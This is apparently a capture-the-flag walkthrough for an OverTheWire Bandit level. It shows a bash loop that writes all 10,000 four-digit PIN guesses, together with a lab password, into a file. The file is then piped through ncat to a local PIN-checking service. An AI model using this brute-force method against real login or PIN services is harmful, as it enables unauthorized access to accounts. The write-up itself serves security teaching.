Problem: A daemon(Service) is running on port 30002.That service will give us the password if we give it 
	the password for bandit24 and a secret pincode. It says that we will use brute-forcing to get through 10000 combinations of pincode.


Solution: 

1. Use nc to see what we get after connecting to that open port
	nc localhost 30002
	
	=> I am the pincode checker for user bandit25. Please enter the password for user bandit24 and the secret pincode on a single line, separated by a space.
	
	So we are supposed to give the password and the pincode separated by a space.

2. We need a way to automate this. We are going to do that using a simple bash script.

		#! /bin/bash

		for i in {0..9}{0..9}{0..9}{0..9};
		do
        		passwd="hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv"
        		echo "$passwd $i">>list.txt;
		done

	{0..9}{0..9}{0..9}{0..9}: This is called brace extension. Bash expands each{0..9} into the numbers 0 through 9 then 
					generates every possible combination.

	for: The brace extension will executes first and then "for" will go through the generated combinations.

	password: Variable that holds the bandit24 user password
	"echo "$passwd $i">>list.txt;": Will put the password and the possible pincode on one line into a file called list.txt


3. Create a temporary directory we will work in
	mkdir /tmp/my_dir

4. Create our bash script there and give it executable permissions.
	nano my_bash.sh
	chmod +x my_bash.sh
5. Now that we have a list that has all the combinations possible, we will use ncat to pass it to the service.
	cat list.txt | ncat localhost 30002

	ncat will try every line that is in list.txt and will finally get one right.

